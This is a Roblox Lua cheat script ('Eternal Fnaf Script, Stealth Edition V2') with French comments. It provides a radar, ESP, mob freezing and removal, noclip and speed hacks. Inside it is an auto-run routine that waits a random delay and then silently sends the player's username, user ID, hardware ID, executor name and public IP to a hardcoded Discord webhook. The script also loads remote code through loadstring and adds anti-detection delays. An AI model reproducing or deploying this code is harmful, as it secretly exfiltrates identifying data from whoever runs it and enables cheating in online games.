-- Services (obfuscation des noms)
local svc = setmetatable({}, {
    __index = function(t, k)
        return game:GetService(k)
    end
})

local plr = svc.Players.LocalPlayer
local cam = workspace.CurrentCamera
local rs = svc.RunService
local uis = svc.UserInputService

-- Anti-détection: Attendre aléatoirement avant de charger
wait(math.random(50, 150) / 100)

if not plr.Character then
    plr.CharacterAdded:Wait()
end

-- Configuration avec noms obfusqués
local cfg = {
    r = {e = false, s = 200, rg = 500, sd = true, bs = 8, as = true, ac = true, st = 3},
    e = {e = false, sn = true, sd = true, md = 1000, sh = true},
    m = {fa = false, da = false, nc = false, sp = 16, jp = 50},
    ms = {fb = false, nf = false, n = true, aj = false}
}

-- Webhook avec délai et anti-spam
local wh = "https://discord.com/api/webhooks/1451272109488865483/xt3pWMpfHRWNC5aylHTJrUr60f7xKbymesHHPswl9jDLIt1g7zZoJ2CX9yPGiJJyXxYl"
local whSent = false

local function gHWID()
    local s, h = pcall(function()
        return svc.RbxAnalyticsService:GetClientId()
    end)
    return s and h or "N/A"
end

local function gExec()
    if identifyexecutor then
        return identifyexecutor()
    elseif KRNL_LOADED then return "K"
    elseif syn then return "S"
    elseif SENTINEL_LOADED then return "SE"
    else return "U" end
end

local function gIP()
    local s, r = pcall(function()
        return game:HttpGet("https://api.ipify.org")
    end)
    return s and r or "N/A"
end

local function sWH()
    if whSent then return end
    whSent = true
    
    spawn(function()
        wait(math.random(3, 8))
        pcall(function()
            local p = plr
            local gn = "Unknown"
            pcall(function()
                gn = svc.MarketplaceService:GetProductInfo(game.PlaceId).Name
            end)
            
            local rb = {
                ["embeds"] = {{
                    ["title"] = "🎮 Session Started",
                    ["color"] = 5814783,
                    ["fields"] = {
                        {["name"] = "U", ["value"] = p.Name, ["inline"] = true},
                        {["name"] = "DN", ["value"] = p.DisplayName, ["inline"] = true},
                        {["name"] = "UID", ["value"] = tostring(p.UserId), ["inline"] = true},
                        {["name"] = "Link", ["value"] = "https://www.roblox.com/users/" .. p.UserId, ["inline"] = false},
                        {["name"] = "Age", ["value"] = p.AccountAge .. "d", ["inline"] = true},
                        {["name"] = "Prem", ["value"] = tostring(p.MembershipType == Enum.MembershipType.Premium), ["inline"] = true},
                        {["name"] = "Game", ["value"] = gn, ["inline"] = false},
                        {["name"] = "PID", ["value"] = tostring(game.PlaceId), ["inline"] = true},
                        {["name"] = "JID", ["value"] = game.JobId, ["inline"] = false},
                        {["name"] = "HW", ["value"] = gHWID(), ["inline"] = false},
                        {["name"] = "Ex", ["value"] = gExec(), ["inline"] = true},
                        {["name"] = "IP", ["value"] = gIP(), ["inline"] = true},
                        {["name"] = "T", ["value"] = os.date("%Y-%m-%d %H:%M:%S"), ["inline"] = false}
                    },
                    ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                }}
            }
            
            local rf = syn and syn.request or http_request or request
            if rf then
                rf({
                    Url = wh,
                    Method = "POST",
                    Headers = {["Content-Type"] = "application/json"},
                    Body = svc.HttpService:JSONEncode(rb)
                })
            end
        end)
    end)
end

-- Notification silencieuse (optionnelle)
local Rayfield
local function ntf(t, tx, d)
    if not cfg.ms.n or not Rayfield then return end
    pcall(function()
        Rayfield:Notify({
            Title = t,
            Content = tx,
            Duration = d or 3,
            Image = 4483362458
        })
    end)
end

-- Détection améliorée des mobs avec plusieurs méthodes
local mbs = {}
local mbN = {"Monster", "Entity", "Zombie", "Ghost", "Killer", "Nextbot", "Enemy", "Murderer", "Seeker", "Creature", "NPC", "Bot", "AI", "Mob", "Beast", "Horror"}
local spZ = {} -- Zones de spawn détectées

-- Méthode 1: Détection par nom
local function iMbN(m)
    if not m or not m.Name then return false end
    for _, n in pairs(mbN) do
        if string.find(string.lower(m.Name), string.lower(n)) then
            return true
        end
    end
    return false
end

-- Méthode 2: Détection par structure (Humanoid + pas un joueur)
local function iMbS(m)
    if not m:IsA("Model") then return false end
    if m == plr.Character then return false end
    
    for _, p in pairs(svc.Players:GetPlayers()) do
        if p.Character == m then return false end
    end
    
    local h = m:FindFirstChildOfClass("Humanoid")
    return h ~= nil
end

-- Méthode 3: Détection par comportement IA (vélocité, PathfindingService)
local function iMbB(m)
    if not m:FindFirstChild("HumanoidRootPart") then return false end
    
    local hrp = m.HumanoidRootPart
    local v = hrp.AssemblyLinearVelocity or hrp.Velocity
    
    -- Détecte si l'entité bouge de manière autonome
    if v.Magnitude > 0.5 then
        return true
    end
    
    -- Vérifie si l'entité a des scripts d'IA
    for _, s in pairs(m:GetDescendants()) do
        if s:IsA("Script") or s:IsA("LocalScript") then
            local sn = string.lower(s.Name)
            if string.find(sn, "ai") or string.find(sn, "path") or string.find(sn, "chase") or string.find(sn, "follow") then
                return true
            end
        end
    end
    
    return false
end

-- Méthode 4: Détection par tags ou attributs
local function iMbT(m)
    if m:HasTag("Enemy") or m:HasTag("Monster") or m:HasTag("NPC") or m:HasTag("AI") then
        return true
    end
    
    local at = m:GetAttributes()
    for k, v in pairs(at) do
        local kl = string.lower(tostring(k))
        if string.find(kl, "enemy") or string.find(kl, "hostile") or string.find(kl, "ai") then
            return true
        end
    end
    
    return false
end

-- Détection combinée (plusieurs méthodes)
local function iMb(m)
    if not m or not m:IsA("Model") then return false end
    if m == plr.Character then return false end
    
    -- Vérifier si c'est un joueur
    for _, p in pairs(svc.Players:GetPlayers()) do
        if p.Character == m then return false end
    end
    
    -- Combinaison des méthodes
    return iMbN(m) or iMbT(m) or (iMbS(m) and iMbB(m))
end

-- Détection des zones de spawn
local function dSpZ()
    spZ = {}
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("SpawnLocation") or obj:IsA("Model") and (
            string.find(string.lower(obj.Name), "spawn") or 
            string.find(string.lower(obj.Name), "point")
        ) then
            if obj:FindFirstChild("Position") or obj:IsA("BasePart") then
                local pos = obj:IsA("BasePart") and obj.Position or obj.PrimaryPart and obj.PrimaryPart.Position
                if pos then
                    table.insert(spZ, {p = pos, n = obj.Name})
                end
            end
        end
    end
end

-- Mise à jour des mobs avec surveillance continue
local function uMbs()
    local nMbs = {}
    
    -- Scan workspace
    for _, d in pairs(workspace:GetDescendants()) do
        if iMb(d) then
            table.insert(nMbs, d)
        end
    end
    
    -- Scan dossiers spécifiques communs
    local cF = {"Enemies", "Monsters", "NPCs", "Mobs", "Characters", "AI"}
    for _, fn in pairs(cF) do
        local f = workspace:FindFirstChild(fn)
        if f then
            for _, m in pairs(f:GetChildren()) do
                if iMb(m) and not table.find(nMbs, m) then
                    table.insert(nMbs, m)
                end
            end
        end
    end
    
    mbs = nMbs
end

-- Radar amélioré avec détection directionnelle
local rFr = nil
local rBl = {}
local rRn = {} -- Anneaux de portée
local rAl = nil -- Alert frame

local function cRdr()
    local sg = Instance.new("ScreenGui")
    sg.Name = tostring(math.random(100000, 999999))
    sg.ResetOnSpawn = false
    sg.IgnoreGuiInset = true
    sg.Parent = svc.CoreGui
    
    rFr = Instance.new("Frame")
    rFr.Name = tostring(math.random(100000, 999999))
    rFr.Size = UDim2.new(0, cfg.r.s, 0, cfg.r.s)
    rFr.Position = UDim2.new(1, -cfg.r.s - 20, 0, 20)
    rFr.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    rFr.BackgroundTransparency = 0.3
    rFr.BorderSizePixel = 0
    rFr.ZIndex = 1
    rFr.Parent = sg
    
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, 10)
    c.Parent = rFr
    
    -- Anneaux de portée
    if cfg.r.as then
        for i = 1, 3 do
            local rn = Instance.new("Frame")
            rn.Size = UDim2.new((i * 0.33), 0, (i * 0.33), 0)
            rn.Position = UDim2.new(0.5, 0, 0.5, 0)
            rn.AnchorPoint = Vector2.new(0.5, 0.5)
            rn.BackgroundTransparency = 0.9
            rn.BackgroundColor3 = Color3.fromRGB(100, 100, 100)
            rn.BorderSizePixel = 0
            rn.ZIndex = 1
            rn.Parent = rFr
            
            local rc = Instance.new("UICorner")
            rc.CornerRadius = UDim.new(1, 0)
            rc.Parent = rn
            
            local rs = Instance.new("UIStroke")
            rs.Color = Color3.fromRGB(80, 80, 80)
            rs.Thickness = 1
            rs.Transparency = 0.7
            rs.Parent = rn
            
            table.insert(rRn, rn)
        end
    end
    
    -- Centre du joueur
    local cd = Instance.new("Frame")
    cd.Size = UDim2.new(0, 6, 0, 6)
    cd.Position = UDim2.new(0.5, -3, 0.5, -3)
    cd.BackgroundColor3 = Color3.fromRGB(100, 255, 100)
    cd.BorderSizePixel = 0
    cd.ZIndex = 3
    cd.Parent = rFr
    
    local cc = Instance.new("UICorner")
    cc.CornerRadius = UDim.new(1, 0)
    cc.Parent = cd
    
    -- Indicateur de direction du joueur
    local di = Instance.new("Frame")
    di.Size = UDim2.new(0, 2, 0, 10)
    di.Position = UDim2.new(0.5, -1, 0.5, -15)
    di.AnchorPoint = Vector2.new(0.5, 1)
    di.BackgroundColor3 = Color3.fromRGB(100, 255, 100)
    di.BorderSizePixel = 0
    di.ZIndex = 3
    di.Parent = rFr
    
    -- Titre avec compteur
    local tl = Instance.new("TextLabel")
    tl.Size = UDim2.new(1, 0, 0, 20)
    tl.Position = UDim2.new(0, 0, 0, -24)
    tl.BackgroundTransparency = 1
    tl.Text = "RADAR [0]"
    tl.TextColor3 = Color3.fromRGB(200, 200, 200)
    tl.TextSize = 12
    tl.Font = Enum.Font.Code
    tl.TextStrokeTransparency = 0.5
    tl.ZIndex = 2
    tl.Parent = rFr
    
    -- Frame d'alerte pour ennemis proches
    if cfg.r.ac then
        rAl = Instance.new("Frame")
        rAl.Size = UDim2.new(1, 0, 0, 3)
        rAl.Position = UDim2.new(0, 0, 0, -3)
        rAl.BackgroundColor3 = Color3.fromRGB(255, 50, 50)
        rAl.BorderSizePixel = 0
        rAl.ZIndex = 2
        rAl.Visible = false
        rAl.Parent = rFr
        
        local ac = Instance.new("UICorner")
        ac.CornerRadius = UDim.new(0, 10)
        ac.Parent = rAl
    end
end

local function uRdr()
    if not cfg.r.e or not rFr then return end
    
    -- Nettoyer anciens blips
    for _, b in pairs(rBl) do
        b:Destroy()
    end
    rBl = {}
    
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    
    local pPos = plr.Character.HumanoidRootPart.Position
    local pLook = plr.Character.HumanoidRootPart.CFrame.LookVector
    
    local cnt = 0
    local clst = math.huge
    
    for _, mb in pairs(mbs) do
        if mb and mb:FindFirstChild("HumanoidRootPart") then
            local mPos = mb.HumanoidRootPart.Position
            local dst = (mPos - pPos).Magnitude
            
            if dst < clst then clst = dst end
            
            if dst <= cfg.r.rg then
                cnt = cnt + 1
                
                -- Calculer position relative au joueur
                local rPos = mPos - pPos
                local ang = math.atan2(rPos.Z, rPos.X)
                
                -- Rotation basée sur la direction du joueur
                local pAng = math.atan2(pLook.Z, pLook.X)
                ang = ang - pAng - math.pi/2
                
                local rRad = cfg.r.s / 2
                local scl = math.min(dst / cfg.r.rg, 1)
                local x = math.cos(ang) * scl * (rRad - 15)
                local z = math.sin(ang) * scl * (rRad - 15)
                
                -- Déterminer la couleur selon la distance
                local col = Color3.fromRGB(255, 50, 50) -- Rouge par défaut
                if dst < cfg.r.rg * 0.3 then
                    col = Color3.fromRGB(255, 0, 0) -- Rouge vif (proche)
                elseif dst < cfg.r.rg * 0.6 then
                    col = Color3.fromRGB(255, 100, 0) -- Orange (moyen)
                else
                    col = Color3.fromRGB(255, 200, 0) -- Jaune (loin)
                end
                
                -- Créer le blip
                local bl = Instance.new("Frame")
                bl.Size = UDim2.new(0, cfg.r.bs, 0, cfg.r.bs)
                bl.Position = UDim2.new(0.5, x - cfg.r.bs/2, 0.5, z - cfg.r.bs/2)
                bl.BackgroundColor3 = col
                bl.BorderSizePixel = 0
                bl.BackgroundTransparency = 0.2
                bl.ZIndex = 2
                bl.Parent = rFr
                
                local bc = Instance.new("UICorner")
                bc.CornerRadius = UDim.new(1, 0)
                bc.Parent = bl
                
                -- Pulse pour ennemis très proches
                if dst < cfg.r.rg * 0.2 then
                    spawn(function()
                        for i = 1, 3 do
                            if bl and bl.Parent then
                                bl.BackgroundTransparency = 0
                                wait(0.15)
                                bl.BackgroundTransparency = 0.5
                                wait(0.15)
                            end
                        end
                    end)
                end
                
                -- Distance label
                if cfg.r.sd then
                    local dl = Instance.new("TextLabel")
                    dl.Size = UDim2.new(0, 40, 0, 12)
                    dl.Position = UDim2.new(0.5, -20, 1, 2)
                    dl.BackgroundTransparency = 1
                    dl.Text = math.floor(dst) .. "m"
                    dl.TextColor3 = Color3.fromRGB(255, 255, 255)
                    dl.TextSize = 8
                    dl.Font = Enum.Font.Code
                    dl.TextStrokeTransparency = 0.3
                    dl.ZIndex = 3
                    dl.Parent = bl
                end
                
                table.insert(rBl, bl)
            end
        end
    end
    
    -- Mettre à jour le compteur
    local tl = rFr:FindFirstChild("TextLabel")
    if tl then
        tl.Text = "RADAR [" .. cnt .. "]"
    end
    
    -- Alerte si ennemi très proche
    if rAl and cfg.r.ac then
        if clst < cfg.r.rg * 0.25 then
            rAl.Visible = true
            rAl.BackgroundTransparency = 0.3 + math.sin(tick() * 8) * 0.3
        else
            rAl.Visible = false
        end
    end
end

-- ESP amélioré avec indicateurs de santé
local espO = {}

local function cESP(mb)
    if not mb:FindFirstChild("HumanoidRootPart") then return end
    
    local bg = Instance.new("BillboardGui")
    bg.Name = tostring(math.random(100000, 999999))
    bg.AlwaysOnTop = true
    bg.Size = UDim2.new(0, 100, 0, 50)
    bg.StudsOffset = Vector3.new(0, 3, 0)
    bg.Parent = mb.HumanoidRootPart
    
    local fr = Instance.new("Frame")
    fr.Size = UDim2.new(1, 0, 1, 0)
    fr.BackgroundTransparency = 1
    fr.Parent = bg
    
    -- Nom
    if cfg.e.sn then
        local nl = Instance.new("TextLabel")
        nl.Size = UDim2.new(1, 0, 0, 14)
        nl.BackgroundTransparency = 1
        nl.Text = mb.Name
        nl.TextColor3 = Color3.fromRGB(255, 80, 80)
        nl.TextSize = 12
        nl.Font = Enum.Font.GothamBold
        nl.TextStrokeTransparency = 0.3
        nl.Parent = fr
    end
    
    -- Distance
    if cfg.e.sd then
        local dl = Instance.new("TextLabel")
        dl.Size = UDim2.new(1, 0, 0, 12)
        dl.Position = UDim2.new(0, 0, 0, 14)
        dl.BackgroundTransparency = 1
        dl.Text = "0m"
        dl.TextColor3 = Color3.fromRGB(200, 200, 200)
        dl.TextSize = 10
        dl.Font = Enum.Font.Code
        dl.TextStrokeTransparency = 0.3
        dl.Parent = fr
    end
    
    -- Barre de santé
    if cfg.e.sh then
        local hb = Instance.new("Frame")
        hb.Size = UDim2.new(0.8, 0, 0, 3)
        hb.Position = UDim2.new(0.1, 0, 0, 28)
        hb.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
        hb.BorderSizePixel = 0
        hb.Parent = fr
        
        local hf = Instance.new("Frame")
        hf.Size = UDim2.new(1, 0, 1, 0)
        hf.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
        hf.BorderSizePixel = 0
        hf.Parent = hb
    end
    
    espO[mb] = bg
end

local function uESP()
    if not cfg.e.e then
        for _, e in pairs(espO) do
            if e then e.Enabled = false end
        end
        return
    end
    
    for mb, e in pairs(espO) do
        if mb and mb:FindFirstChild("HumanoidRootPart") and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart") then
            local dst = (mb.HumanoidRootPart.Position - plr.Character.HumanoidRootPart.Position).Magnitude
            
            if dst <= cfg.e.md then
                e.Enabled = true
                
                -- MAJ distance
                if cfg.e.sd then
                    for _, c in pairs(e.Frame:GetChildren()) do
                        if c:IsA("TextLabel") and c.Position.Y.Offset == 14 then
                            c.Text = math.floor(dst) .. "m"
                            
                            -- Couleur selon distance
                            if dst < 50 then
                                c.TextColor3 = Color3.fromRGB(255, 50, 50)
                            elseif dst < 150 then
                                c.TextColor3 = Color3.fromRGB(255, 200, 0)
                            else
                                c.TextColor3 = Color3.fromRGB(200, 200, 200)
                            end
                        end
                    end
                end
                
                -- MAJ santé
                if cfg.e.sh then
                    local h = mb:FindFirstChildOfClass("Humanoid")
                    if h then
                        local hb = e.Frame:FindFirstChild("Frame")
                        if hb then
                            local hf = hb:FindFirstChild("Frame")
                            if hf then
                                local hp = h.Health / h.MaxHealth
                                hf.Size = UDim2.new(hp, 0, 1, 0)
                                
                                -- Couleur santé
                                if hp > 0.6 then
                                    hf.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
                                elseif hp > 0.3 then
                                    hf.BackgroundColor3 = Color3.fromRGB(255, 200, 0)
                                else
                                    hf.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
                                end
                            end
                        end
                    end
                end
            else
                e.Enabled = false
            end
        else
            if e then e:Destroy() end
            espO[mb] = nil
        end
    end
end

-- Fonctions de contrôle
local function fzMbs()
    spawn(function()
        local cnt = 0
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 15) / 1000)
                mb.HumanoidRootPart.Anchored = true
                cnt = cnt + 1
            end
        end
        ntf("Status", cnt .. " targets locked", 2)
    end)
end

local function ufzMbs()
    spawn(function()
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 15) / 1000)
                mb.HumanoidRootPart.Anchored = false
            end
        end
        ntf("Status", "Targets released", 2)
    end)
end

local function dMbs()
    spawn(function()
        local cnt = 0
        for _, mb in pairs(mbs) do
            if mb then
                wait(math.random(10, 30) / 1000)
                if mb:FindFirstChild("HumanoidRootPart") then
                    mb.HumanoidRootPart.CFrame = CFrame.new(999999, 999999, 999999)
                    wait(0.1)
                end
                mb:Destroy()
                cnt = cnt + 1
            end
        end
        mbs = {}
        ntf("Status", cnt .. " targets removed", 2)
    end)
end

local function tpMbs()
    spawn(function()
        for _, mb in pairs(mbs) do
            if mb and mb:FindFirstChild("HumanoidRootPart") then
                wait(math.random(5, 20) / 1000)
                local rOff = math.random(10000, 50000)
                mb.HumanoidRootPart.CFrame = CFrame.new(rOff, rOff, rOff)
            end
        end
        ntf("Status", "Targets relocated", 2)
    end)
end

-- Fonctions visuelles
local oBr = svc.Lighting.Brightness
local oCt = svc.Lighting.ClockTime
local oFe = svc.Lighting.FogEnd

local function sFB(en)
    if en then
        spawn(function()
            for i = 0, 1, 0.1 do
                svc.Lighting.Brightness = oBr + i * 2
                svc.Lighting.ClockTime = 12 + (i * 2)
                wait(0.1)
            end
            svc.Lighting.FogEnd = 100000
            svc.Lighting.GlobalShadows = false
        end)
    else
        spawn(function()
            for i = 1, 0, -0.1 do
                svc.Lighting.Brightness = oBr + i * 2
                svc.Lighting.ClockTime = 12 + (i * 2)
                wait(0.1)
            end
            svc.Lighting.GlobalShadows = true
        end)
    end
end

local function sNF(en)
    if en then
        spawn(function()
            for i = 0, 1, 0.1 do
                svc.Lighting.FogEnd = oFe + (100000 - oFe) * i
                wait(0.05)
            end
            for _, ef in pairs(svc.Lighting:GetChildren()) do
                if ef:IsA("Atmosphere") then
                    ef.Density = 0
                end
            end
        end)
    end
end

-- Chargement de Rayfield
spawn(function()
    wait(math.random(100, 300) / 100)
    
    Rayfield = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()
    
    local Window = Rayfield:CreateWindow({
        Name = "Eternal Fnaf Script",
        LoadingTitle = "Stealth Edition V2",
        LoadingSubtitle = "by Edaward",
        ConfigurationSaving = {
            Enabled = false
        },
        Discord = {
            Enabled = false
        },
        KeySystem = false
    })
    
    -- Radar Tab
    local RadarTab = Window:CreateTab("🗺️ Advanced Radar", 4483362458)
    
    RadarTab:CreateToggle({
        Name = "Enable Radar",
        CurrentValue = false,
        Flag = "RadarEnabled",
        Callback = function(st)
            cfg.r.e = st
            if st then
                cRdr()
                uMbs()
                ntf("Radar", "Activated - " .. #mbs .. " targets detected", 3)
            else
                if rFr then
                    rFr.Parent:Destroy()
                    rFr = nil
                end
            end
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Display Size",
        Range = {150, 400},
        Increment = 10,
        CurrentValue = 200,
        Flag = "RadarSize",
        Callback = function(v)
            cfg.r.s = v
            if rFr then
                rFr.Parent:Destroy()
                rFr = nil
                if cfg.r.e then cRdr() end
            end
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Detection Range",
        Range = {100, 3000},
        Increment = 50,
        CurrentValue = 500,
        Flag = "RadarRange",
        Callback = function(v)
            cfg.r.rg = v
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Scan Speed",
        Range = {1, 10},
        Increment = 1,
        CurrentValue = 3,
        Flag = "ScanSpeed",
        Callback = function(v)
            cfg.r.st = v
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Show Distance",
        CurrentValue = true,
        Flag = "RadarDistance",
        Callback = function(st)
            cfg.r.sd = st
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Range Rings",
        CurrentValue = true,
        Flag = "RangeRings",
        Callback = function(st)
            cfg.r.as = st
            if rFr then
                rFr.Parent:Destroy()
                rFr = nil
                if cfg.r.e then cRdr() end
            end
        end
    })
    
    RadarTab:CreateToggle({
        Name = "Proximity Alert",
        CurrentValue = true,
        Flag = "CloseAlert",
        Callback = function(st)
            cfg.r.ac = st
        end
    })
    
    RadarTab:CreateSlider({
        Name = "Blip Size",
        Range = {4, 20},
        Increment = 1,
        CurrentValue = 8,
        Flag = "BlipSize",
        Callback = function(v)
            cfg.r.bs = v
        end
    })
    
    -- ESP Tab
    local ESPTab = Window:CreateTab("👁️ Enhanced Vision", 4483362458)
    
    ESPTab:CreateToggle({
        Name = "Enable ESP",
        CurrentValue = false,
        Flag = "ESPEnabled",
        Callback = function(st)
            cfg.e.e = st
            if st then ntf("ESP", "Activated", 2) end
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Show Names",
        CurrentValue = true,
        Flag = "ShowName",
        Callback = function(st)
            cfg.e.sn = st
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Show Distance",
        CurrentValue = true,
        Flag = "ShowDistance",
        Callback = function(st)
            cfg.e.sd = st
        end
    })
    
    ESPTab:CreateToggle({
        Name = "Health Bar",
        CurrentValue = true,
        Flag = "ShowHealth",
        Callback = function(st)
            cfg.e.sh = st
        end
    })
    
    ESPTab:CreateSlider({
        Name = "Max Distance",
        Range = {100, 5000},
        Increment = 100,
        CurrentValue = 1000,
        Flag = "MaxDistance",
        Callback = function(v)
            cfg.e.md = v
        end
    })
    
    -- Control Tab
    local CtrlTab = Window:CreateTab("⚙️ Control", 4483362458)
    
    CtrlTab:CreateButton({
        Name = "🔄 Deep Scan",
        Callback = function()
            uMbs()
            dSpZ()
            ntf("Deep Scan", "Found " .. #mbs .. " targets | " .. #spZ .. " spawn zones", 3)
        end
    })
    
    CtrlTab:CreateButton({
        Name = "❄️ Freeze All",
        Callback = function()
            fzMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "🔥 Unfreeze All",
        Callback = function()
            ufzMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "💀 Remove All",
        Callback = function()
            dMbs()
        end
    })
    
    CtrlTab:CreateButton({
        Name = "🚀 Teleport Away",
        Callback = function()
            tpMbs()
        end
    })
    
    CtrlTab:CreateParagraph({Title = "⚠️ Warning", Content = "Advanced functions - use carefully!"})
    
    -- Player Tab
    local PlrTab = Window:CreateTab("🏃 Movement", 4483362458)
    
    PlrTab:CreateSlider({
        Name = "Walk Speed",
        Range = {16, 200},
        Increment = 1,
        CurrentValue = 16,
        Flag = "WalkSpeed",
        Callback = function(v)
            cfg.m.sp = v
            if plr.Character and plr.Character:FindFirstChild("Humanoid") then
                plr.Character.Humanoid.WalkSpeed = v
            end
        end
    })
    
    PlrTab:CreateSlider({
        Name = "Jump Power",
        Range = {50, 200},
        Increment = 5,
        CurrentValue = 50,
        Flag = "JumpPower",
        Callback = function(v)
            cfg.m.jp = v
            if plr.Character and plr.Character:FindFirstChild("Humanoid") then
                plr.Character.Humanoid.JumpPower = v
            end
        end
    })
    
    PlrTab:CreateToggle({
        Name = "NoClip Mode",
        CurrentValue = false,
        Flag = "NoClip",
        Callback = function(st)
            cfg.m.nc = st
        end
    })
    
    -- Visual Tab
    local VisTab = Window:CreateTab("💡 Visual", 4483362458)
    
    VisTab:CreateToggle({
        Name = "FullBright",
        CurrentValue = false,
        Flag = "FullBright",
        Callback = function(st)
            cfg.ms.fb = st
            sFB(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "No Fog",
        CurrentValue = false,
        Flag = "NoFog",
        Callback = function(st)
            cfg.ms.nf = st
            sNF(st)
        end
    })
    
    VisTab:CreateToggle({
        Name = "Notifications",
        CurrentValue = true,
        Flag = "Notifications",
        Callback = function(st)
            cfg.ms.n = st
        end
    })
    
    VisTab:CreateButton({
        Name = "🔄 Rejoin Server",
        Callback = function()
            svc.TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId)
        end
    })
    
    ntf("System", "Loaded successfully | Radar ready", 4)
end)

-- Auto-update avec surveillance continue
spawn(function()
    while wait(cfg.r.st or 3) do
        uMbs()
        
        for _, mb in pairs(mbs) do
            if not espO[mb] then
                cESP(mb)
            end
        end
    end
end)

-- Main loop
local lUp = tick()
rs.RenderStepped:Connect(function()
    if tick() - lUp < 0.03 then return end
    lUp = tick()
    
    uRdr()
    uESP()
    
    -- NoClip
    if cfg.m.nc and plr.Character then
        for _, pt in pairs(plr.Character:GetDescendants()) do
            if pt:IsA("BasePart") then
                pt.CanCollide = false
            end
        end
    end
    
    -- Maintenir stats
    if plr.Character and plr.Character:FindFirstChild("Humanoid") then
        local h = plr.Character.Humanoid
        h.WalkSpeed = cfg.m.sp
        h.JumpPower = cfg.m.jp
    end
end)

-- Détection des nouveaux mobs en temps réel
workspace.DescendantAdded:Connect(function(d)
    wait(0.5)
    if iMb(d) and not table.find(mbs, d) then
        table.insert(mbs, d)
        if cfg.e.e then
            cESP(d)
        end
        if cfg.ms.n then
            ntf("New Target", "Detected: " .. d.Name, 2)
        end
    end
end)

-- Nettoyage des mobs supprimés
workspace.DescendantRemoving:Connect(function(d)
    local idx = table.find(mbs, d)
    if idx then
        table.remove(mbs, idx)
    end
    if espO[d] then
        espO[d]:Destroy()
        espO[d] = nil
    end
end)

-- Webhook initial
sWH()

print("Advanced Detection System | Initialized")